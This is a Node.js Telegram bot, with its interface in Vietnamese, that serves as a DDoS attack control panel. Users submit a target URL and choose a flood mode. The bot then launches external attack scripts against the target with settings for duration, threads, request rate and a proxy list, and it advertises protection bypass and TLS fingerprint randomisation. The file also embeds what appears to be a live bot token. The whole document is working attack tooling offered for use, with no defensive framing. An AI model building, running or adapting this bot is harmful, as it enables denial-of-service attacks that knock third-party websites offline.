const { Telegraf, Markup, session } = require('telegraf');
const { exec, spawn } = require('child_process');
const fs = require('fs');
const path = require('path');
const axios = require('axios');

const BOT_TOKEN = '7814736576:AAG6XmVEqVmlGrxrfUT16gBlxlSXDsffTSA';
const ADMIN_IDS = [7780640154];
const bot = new Telegraf(BOT_TOKEN);

// Database
const userDB = new Map();
const attackDB = new Map();
const proxyDB = new Map();

// Kiểm tra file tồn tại
function checkRequiredFiles() {
    const requiredFiles = ['kill.js', 'floodvip.js', 'bypass.js', 'flood.js', 'proxy.txt'];
    const missingFiles = [];
    
    requiredFiles.forEach(file => {
        if (!fs.existsSync(file)) {
            missingFiles.push(file);
        }
    });
    
    return missingFiles;
}

// Menu chính siêu đẹp
const mainMenu = Markup.keyboard([
    ['🚀 TẤN CÔNG DDOS', '📊 TRẠNG THÁI'],
    ['⚙️ CÀI ĐẶT', '🆘 TRỢ GIÚP'],
    ['👑 ADMIN PANEL']
]).resize().oneTime();

// Menu phương thức tấn công
const attackMethodsMenu = Markup.inlineKeyboard([
    [
        Markup.button.callback('💀 KILL MODE', 'method_kill'),
        Markup.button.callback('🔥 FLOOD VIP', 'method_floodvip')
    ],
    [
        Markup.button.callback('🚨 BYPASS MODE', 'method_bypass'),
        Markup.button.callback('🌊 FLOOD BASIC', 'method_flood')
    ],
    [
        Markup.button.callback('❌ HỦY', 'cancel')
    ]
]);

// Menu cài đặt
const settingsMenu = Markup.inlineKeyboard([
    [
        Markup.button.callback('⏰ THỜI GIAN', 'set_time'),
        Markup.button.callback('🧵 LUỒNG', 'set_threads')
    ],
    [
        Markup.button.callback('📊 TỐC ĐỘ', 'set_rate'),
        Markup.button.callback('🎯 PHƯƠNG THỨC', 'set_method')
    ],
    [
        Markup.button.callback('🔙 BACK', 'back_main')
    ]
]);

// Menu chọn phương thức
const methodMenu = Markup.inlineKeyboard([
    [
        Markup.button.callback('💀 KILL', 'change_kill'),
        Markup.button.callback('🔥 FLOOD VIP', 'change_floodvip')
    ],
    [
        Markup.button.callback('🚨 BYPASS', 'change_bypass'),
        Markup.button.callback('🌊 FLOOD BASIC', 'change_flood')
    ],
    [
        Markup.button.callback('🔙 BACK', 'back_settings')
    ]
]);

bot.use(session());

// Hàm format thời gian
function formatTime(seconds) {
    const hours = Math.floor(seconds / 3600);
    const minutes = Math.floor((seconds % 3600) / 60);
    const secs = seconds % 60;
    return `${hours.toString().padStart(2, '0')}:${minutes.toString().padStart(2, '0')}:${secs.toString().padStart(2, '0')}`;
}

// Hàm tạo ID tấn công
function generateAttackId() {
    return Math.random().toString(36).substr(2, 9).toUpperCase();
}

// Hàm kiểm tra admin
function isAdmin(userId) {
    return ADMIN_IDS.includes(parseInt(userId));
}

// Hàm đếm proxy
function countProxies() {
    try {
        if (fs.existsSync('proxy.txt')) {
            const proxies = fs.readFileSync('proxy.txt', 'utf8').split('\n').filter(p => p.trim());
            return proxies.length;
        }
    } catch (error) {
        console.log('Lỗi đọc proxy:', error);
    }
    return 0;
}

bot.start((ctx) => {
    const missingFiles = checkRequiredFiles();
    
    if (missingFiles.length > 0) {
        return ctx.replyWithHTML(`
❌ <b>THIẾU FILE QUAN TRỌNG!</b>

Các file sau không tồn tại:
<code>${missingFiles.join('\n')}</code>

📌 <b>Cách khắc phục:</b>
1. Đảm bảo các file attack có trong thư mục
2. File proxy.txt chứa danh sách proxy
        `);
    }

    ctx.session = {
        attackConfig: {
            method: 'kill',
            time: 60,
            threads: 50,
            rate: 100,
            target: ''
        },
        step: 'main'
    };

    const proxyCount = countProxies();

    ctx.replyWithHTML(`
<b>🔥 DDOS BOT - SIÊU MẠNH 🔥</b>

<code>██████╗ ██████╗  ██████╗ ███████╗
██╔══██╗██╔══██╗██╔═══██╗██╔════╝
██║  ██║██║  ██║██║   ██║███████╗
██║  ██║██║  ██║██║   ██║╚════██║
██████╔╝██████╔╝╚██████╔╝███████║
╚═════╝ ╚═════╝  ╚═════╝ ╚══════╝</code>

Chào mừng <b>${ctx.from.first_name}</b>!
Bot DDoS mạnh nhất đã sẵn sàng!

🔗 <b>Proxy có sẵn:</b> ${proxyCount} cái
🎯 <b>5 phương thức tấn công</b>
⚡ <b>Performance cực đỉnh</b>
    `, mainMenu);
});

// Xử lý tin nhắn
bot.on('text', async (ctx) => {
    const text = ctx.message.text;
    const userId = ctx.from.id;

    if (text.includes('http')) {
        ctx.session.attackConfig.target = text;
        ctx.session.step = 'method_select';
        
        return ctx.replyWithHTML(`
🎯 <b>ĐÃ NHẬN TARGET!</b>

🔗 <b>URL:</b> <code>${text}</code>

📌 <b>Chọn phương thức tấn công:</b>
        `, attackMethodsMenu);
    }

    switch(text) {
        case '🚀 TẤN CÔNG DDOS':
            ctx.replyWithHTML(`
<b>🎯 HƯỚNG DẪN TẤN CÔNG</b>

Gửi URL target theo định dạng:
<code>https://example.com</code>

📌 <b>5 PHƯƠNG THỨC TẤN CÔNG:</b>
• <b>💀 KILL MODE</b> - Tấn công hủy diệt HTTP/2
• <b>🔥 FLOOD VIP</b> - Flood tốc độ cao + RAM  
• <b>🚨 BYPASS MODE</b> - Vượt qua protection
• <b>🌊 FLOOD BASIC</b> - Flood cơ bản

💡 <b>Cấu hình mặc định:</b>
⏰ Thời gian: 60s
🧵 Luồng: 50
📊 Tốc độ: 100 RPS
            `);
            break;

        case '📊 TRẠNG THÁI':
            const activeAttacks = Array.from(attackDB.values()).filter(a => a.status === 'running');
            const proxyCount = countProxies();
            let statusText = '';
            
            if (activeAttacks.length === 0) {
                statusText = '🔴 Không có cuộc tấn công nào đang chạy';
            } else {
                statusText = `🟢 Đang chạy <b>${activeAttacks.length}</b> cuộc tấn công:\n\n`;
                activeAttacks.forEach(attack => {
                    const duration = Math.floor((new Date() - attack.startTime) / 1000);
                    statusText += `🆔 <code>${attack.id}</code>\n🎯 ${attack.target}\n🔧 ${attack.method.toUpperCase()}\n⏰ ${formatTime(duration)}\n\n`;
                });
            }
            
            statusText += `\n🔗 <b>Proxy có sẵn:</b> ${proxyCount} cái`;
            
            ctx.replyWithHTML(statusText);
            break;

        case '⚙️ CÀI ĐẶT':
            const config = ctx.session.attackConfig;
            const proxyCountSetting = countProxies();
            ctx.replyWithHTML(`
<b>⚙️ CÀI ĐẶT TẤN CÔNG</b>

📋 <b>Thông số hiện tại:</b>
⏰ Thời gian: <b>${config.time}s</b>
🧵 Luồng: <b>${config.threads}</b>  
📊 Tốc độ: <b>${config.rate} RPS</b>
🎯 Phương thức: <b>${config.method.toUpperCase()}</b>
🔗 Proxy: <b>${proxyCountSetting} cái</b>

Chọn thông số để thay đổi:
            `, settingsMenu);
            break;

        case '🆘 TRỢ GIÚP':
            ctx.replyWithHTML(`
<b>🆘 HƯỚNG DẪN SỬ DỤNG</b>

📌 <b>CÁC LỆNH CHÍNH:</b>
• Gửi URL để bắt đầu tấn công
• Menu TẤN CÔNG DDOS: Hướng dẫn chi tiết
• Menu TRẠNG THÁI: Xem attack đang chạy
• Menu CÀI ĐẶT: Thay đổi thông số

🔧 <b>5 PHƯƠNG THỨC TẤN CÔNG:</b>
• <b>💀 KILL MODE</b>: Tấn công hủy diệt HTTP/2
• <b>🔥 FLOOD VIP</b>: Flood tốc độ cao + RAM
• <b>🚨 BYPASS MODE</b>: Vượt qua protection  
• <b>🌊 FLOOD BASIC</b>: Flood cơ bản

⚡ <b>THÔNG SỐ KỸ THUẬT:</b>
• Hỗ trợ HTTP/2, HTTP/1.1
• Multi-threading với cluster
• Proxy rotation tự động
• TLS fingerprint randomization

⚠️ <b>LƯU Ý QUAN TRỌNG:</b>
• Đảm bảo có file proxy.txt
• Target phải có http/https
• Bot tự động dừng sau timeout
• Chỉ admin được thêm proxy
            `);
            break;

        case '👑 ADMIN PANEL':
            if (!isAdmin(userId)) {
                return ctx.reply('❌ Chỉ admin mới có quyền truy cập!');
            }
            
            const adminMenu = Markup.inlineKeyboard([
                [Markup.button.callback('📊 THỐNG KÊ', 'admin_stats')],
                [Markup.button.callback('🔄 RELOAD PROXY', 'admin_reload_proxy')],
                [Markup.button.callback('🚫 DỪNG ALL', 'admin_stop_all')],
                [Markup.button.callback('📥 ADD PROXY', 'admin_add_proxy')],
                [Markup.button.callback('🔙 BACK', 'back_main')]
            ]);
            
            ctx.replyWithHTML('<b>👑 ADMIN PANEL</b>\nChọn chức năng:', adminMenu);
            break;

        default:
            ctx.reply('Vui lòng sử dụng menu hoặc gửi URL target');
    }
});

// Xử lý callback query
bot.on('callback_query', async (ctx) => {
    const data = ctx.callbackQuery.data;
    const userId = ctx.from.id;
    
    await ctx.answerCbQuery();

    switch(data) {
        case 'method_kill':
            ctx.session.attackConfig.method = 'kill';
            await startAttack(ctx, 'kill.js');
            break;
            
        case 'method_floodvip':
            ctx.session.attackConfig.method = 'floodvip';
            await startAttack(ctx, 'floodvip.js');
            break;
            
        case 'method_bypass':
            ctx.session.attackConfig.method = 'bypass';
            await startAttack(ctx, 'bypass.js');
            break;

        case 'method_flood':
            ctx.session.attackConfig.method = 'flood';
            await startAttack(ctx, 'flood.js');
            break;
            
        case 'set_time':
            ctx.session.step = 'setting_time';
            ctx.reply('⏰ Nhập thời gian tấn công (giây):');
            break;
            
        case 'set_threads':
            ctx.session.step = 'setting_threads';
            ctx.reply('🧵 Nhập số luồng:');
            break;
            
        case 'set_rate':
            ctx.session.step = 'setting_rate';
            ctx.reply('📊 Nhập tốc độ (RPS):');
            break;

        case 'set_method':
            ctx.session.step = 'setting_method';
            ctx.replyWithHTML('🎯 <b>Chọn phương thức tấn công:</b>', methodMenu);
            break;

        case 'change_kill':
            ctx.session.attackConfig.method = 'kill';
            ctx.session.step = 'main';
            ctx.reply('✅ Đã chọn phương thức: 💀 KILL MODE', settingsMenu);
            break;

        case 'change_floodvip':
            ctx.session.attackConfig.method = 'floodvip';
            ctx.session.step = 'main';
            ctx.reply('✅ Đã chọn phương thức: 🔥 FLOOD VIP', settingsMenu);
            break;

        case 'change_bypass':
            ctx.session.attackConfig.method = 'bypass';
            ctx.session.step = 'main';
            ctx.reply('✅ Đã chọn phương thức: 🚨 BYPASS MODE', settingsMenu);
            break;

        case 'change_flood':
            ctx.session.attackConfig.method = 'flood';
            ctx.session.step = 'main';
            ctx.reply('✅ Đã chọn phương thức: 🌊 FLOOD BASIC', settingsMenu);
            break;
            
        case 'admin_stats':
            if (!isAdmin(userId)) return;
            const stats = getStats();
            ctx.replyWithHTML(stats);
            break;
            
        case 'admin_reload_proxy':
            if (!isAdmin(userId)) return;
            reloadProxies();
            ctx.reply('✅ Đã reload danh sách proxy!');
            break;

        case 'admin_add_proxy':
            if (!isAdmin(userId)) return;
            ctx.replyWithHTML(`
📥 <b>THÊM PROXY MỚI</b>

Để thêm proxy, hãy reply tin nhắn này với file <code>proxy.txt</code> và gõ lệnh:
<code>/proxy</code>

📌 <b>Định dạng proxy:</b>
<code>ip:port</code> hoặc <code>ip:port:username:password</code>
            `);
            break;
            
        case 'admin_stop_all':
            if (!isAdmin(userId)) return;
            stopAllAttacks();
            ctx.reply('🚫 Đã dừng tất cả cuộc tấn công!');
            break;

        case 'back_settings':
            ctx.session.step = 'main';
            ctx.reply('🔙 Quay lại cài đặt', settingsMenu);
            break;
            
        case 'back_main':
            ctx.session.step = 'main';
            ctx.reply('🔙 Quay lại menu chính', mainMenu);
            break;
            
        case 'cancel':
            ctx.session.step = 'main';
            ctx.reply('❌ Đã hủy', mainMenu);
            break;
    }
});

// Hàm bắt đầu tấn công
async function startAttack(ctx, scriptFile) {
    const config = ctx.session.attackConfig;
    const userId = ctx.from.id;
    
    if (!config.target) {
        return ctx.reply('❌ Chưa có target!');
    }

    const attackId = generateAttackId();
    const proxyCount = countProxies();
    
    if (proxyCount === 0) {
        return ctx.reply('❌ Không có proxy nào trong file proxy.txt!');
    }

    const methodNames = {
        'kill': '💀 KILL MODE',
        'floodvip': '🔥 FLOOD VIP', 
        'bypass': '🚨 BYPASS MODE',
        'flood': '🌊 FLOOD BASIC'
    };

    attackDB.set(attackId, {
        id: attackId,
        userId: userId,
        target: config.target,
        method: config.method,
        config: { ...config },
        status: 'running',
        startTime: new Date(),
        process: null
    });

    // Build command
    const command = `node`;
    const args = [
        scriptFile,
        config.target,
        config.time.toString(),
        config.rate.toString(),
        config.threads.toString(),
        'proxy.txt'
    ];

    const attackMessage = await ctx.replyWithHTML(`
<b>🚀 BẮT ĐẦU TẤN CÔNG!</b>

🆔 <b>ID:</b> <code>${attackId}</code>
🎯 <b>Target:</b> <code>${config.target}</code>
🔧 <b>Phương thức:</b> ${methodNames[config.method]}
⏰ <b>Thời gian:</b> ${config.time}s
🧵 <b>Luồng:</b> ${config.threads}
📊 <b>Tốc độ:</b> ${config.rate} RPS
🔗 <b>Proxy:</b> ${proxyCount} cái

⚡ <b>Đang khởi chạy...</b>
    `);

    try {
        const attackProcess = spawn(command, args, {
            shell: true,
            stdio: 'pipe'
        });

        // Lưu process để có thể dừng sau
        const attack = attackDB.get(attackId);
        attack.process = attackProcess;

        let output = '';
        let errorOutput = '';

        attackProcess.stdout.on('data', (data) => {
            output += data.toString();
        });

        attackProcess.stderr.on('data', (data) => {
            errorOutput += data.toString();
        });

        attackProcess.on('close', (code) => {
            const updatedAttack = attackDB.get(attackId);
            if (updatedAttack) {
                updatedAttack.status = 'completed';
                updatedAttack.endTime = new Date();
                
                const duration = Math.floor((updatedAttack.endTime - updatedAttack.startTime) / 1000);
                
                if (code === 0) {
                    ctx.replyWithHTML(`
<b>✅ TẤN CÔNG THÀNH CÔNG!</b>

🆔 <b>ID:</b> <code>${attackId}</code>
🎯 <b>Target:</b> <code>${config.target}</code>
🔧 <b>Phương thức:</b> ${methodNames[config.method]}
⏱️ <b>Thời gian:</b> ${formatTime(duration)}
📊 <b>Luồng:</b> ${config.threads}

🔥 <b>Target đã bị hạ gục hoàn toàn!</b>
                    `);
                } else {
                    ctx.replyWithHTML(`
<b>❌ TẤN CÔNG LỖI!</b>

🆔 <b>ID:</b> <code>${attackId}</code>
🎯 <b>Target:</b> <code>${config.target}</code>
🔧 <b>Phương thức:</b> ${methodNames[config.method]}
💥 <b>Mã lỗi:</b> ${code}

📌 Kiểm tra lại target và proxy!
                    `);
                }
            }
        });

        // Timeout
        setTimeout(() => {
            if (attackProcess && !attackProcess.killed) {
                attackProcess.kill();
            }
        }, config.time * 1000 + 10000);

    } catch (error) {
        ctx.reply(`💥 Lỗi hệ thống: ${error.message}`);
    }
}

// Hàm reload proxy
function reloadProxies() {
    console.log('Reloading proxies...');
}

// Hàm dừng tất cả attack
function stopAllAttacks() {
    let stoppedCount = 0;
    attackDB.forEach(attack => {
        if (attack.status === 'running' && attack.process) {
            attack.process.kill();
            attack.status = 'stopped';
            stoppedCount++;
        }
    });
    return stoppedCount;
}

// Hàm thống kê
function getStats() {
    const totalAttacks = attackDB.size;
    const runningAttacks = Array.from(attackDB.values()).filter(a => a.status === 'running').length;
    const completedAttacks = Array.from(attackDB.values()).filter(a => a.status === 'completed').length;
    const proxyCount = countProxies();
    
    // Thống kê phương thức
    const methodStats = {};
    attackDB.forEach(attack => {
        methodStats[attack.method] = (methodStats[attack.method] || 0) + 1;
    });
    
    let methodText = '';
    Object.keys(methodStats).forEach(method => {
        methodText += `• ${method.toUpperCase()}: ${methodStats[method]}\n`;
    });
    
    return `
<b>📊 THỐNG KÊ HỆ THỐNG</b>

🔢 <b>Tổng attack:</b> ${totalAttacks}
🟢 <b>Đang chạy:</b> ${runningAttacks}
✅ <b>Hoàn thành:</b> ${completedAttacks}
🔗 <b>Proxy có sẵn:</b> ${proxyCount}
👥 <b>Người dùng:</b> ${userDB.size}

📈 <b>Thống kê phương thức:</b>
${methodText}

💪 <b>System: READY</b>
    `;
}

// Lệnh thêm proxy cho admin
bot.command('proxy', async (ctx) => {
    const userId = ctx.from.id;
    
    if (!isAdmin(userId)) {
        return ctx.reply('❌ Chỉ admin mới có quyền thêm proxy!');
    }

    if (!ctx.message.reply_to_message || !ctx.message.reply_to_message.document) {
        return ctx.reply('❌ Hãy reply tin nhắn này với file proxy.txt!');
    }

    const file = ctx.message.reply_to_message.document;
    
    if (file.file_name !== 'proxy.txt') {
        return ctx.reply('❌ File phải có tên proxy.txt!');
    }

    try {
        const fileLink = await ctx.telegram.getFileLink(file.file_id);
        const response = await axios.get(fileLink, { responseType: 'stream' });
        
        const writeStream = fs.createWriteStream('proxy.txt');
        response.data.pipe(writeStream);
        
        await new Promise((resolve, reject) => {
            writeStream.on('finish', resolve);
            writeStream.on('error', reject);
        });

        const proxyCount = countProxies();
        
        ctx.replyWithHTML(`
✅ <b>ĐÃ THÊM PROXY THÀNH CÔNG!</b>

📁 <b>File:</b> proxy.txt
🔢 <b>Số proxy:</b> ${proxyCount} cái
🕒 <b>Thời gian:</b> ${new Date().toLocaleString('vi-VN')}

🔥 <b>Bot đã sẵn sàng với proxy mới!</b>
        `);
        
    } catch (error) {
        ctx.reply(`💥 Lỗi khi thêm proxy: ${error.message}`);
    }
});

// Xử lý các bước cài đặt
bot.on('text', async (ctx) => {
    if (!ctx.session || !ctx.session.step) return;
    
    const text = ctx.message.text;
    const step = ctx.session.step;

    if (step.startsWith('setting_')) {
        const value = parseInt(text);
        
        if (isNaN(value) || value <= 0) {
            return ctx.reply('❌ Giá trị phải là số dương!');
        }

        switch(step) {
            case 'setting_time':
                if (value > 3600) {
                    return ctx.reply('❌ Thời gian tối đa là 3600s (1 giờ)!');
                }
                ctx.session.attackConfig.time = value;
                ctx.reply(`✅ Đã đặt thời gian: ${value}s`);
                break;
                
            case 'setting_threads':
                if (value > 1000) {
                    return ctx.reply('❌ Số luồng tối đa là 1000!');
                }
                ctx.session.attackConfig.threads = value;
                ctx.reply(`✅ Đã đặt số luồng: ${value}`);
                break;
                
            case 'setting_rate':
                if (value > 10000) {
                    return ctx.reply('❌ Tốc độ tối đa là 10000 RPS!');
                }
                ctx.session.attackConfig.rate = value;
                ctx.reply(`✅ Đã đặt tốc độ: ${value} RPS`);
                break;
        }
        
        ctx.session.step = 'main';
        ctx.reply('⚙️ Quay lại menu cài đặt?', settingsMenu);
    }
});

// Khởi động bot
bot.launch().then(() => {
    console.log('🔥 DDoS Bot siêu mạnh đã khởi động!');
    console.log('📁 Danh sách file attack: kill.js, floodvip.js, bypass.js, flood.js');
    
    const missingFiles = checkRequiredFiles();
    if (missingFiles.length > 0) {
        console.log('❌ Thiếu file:', missingFiles);
    } else {
        const proxyCount = countProxies();
        console.log(`✅ Tất cả file đã sẵn sàng!`);
        console.log(`🔗 Proxy có sẵn: ${proxyCount} cái`);
    }
});

process.on('SIGINT', () => {
    console.log('🚫 Đang dừng bot...');
    const stopped = stopAllAttacks();
    console.log(`✅ Đã dừng ${stopped} cuộc tấn công`);
    bot.stop('SIGINT');
});

process.on('SIGTERM', () => {
    console.log('🚫 Đang dừng bot...');
    const stopped = stopAllAttacks();
    console.log(`✅ Đã dừng ${stopped} cuộc tấn công`);
    bot.stop('SIGTERM');
});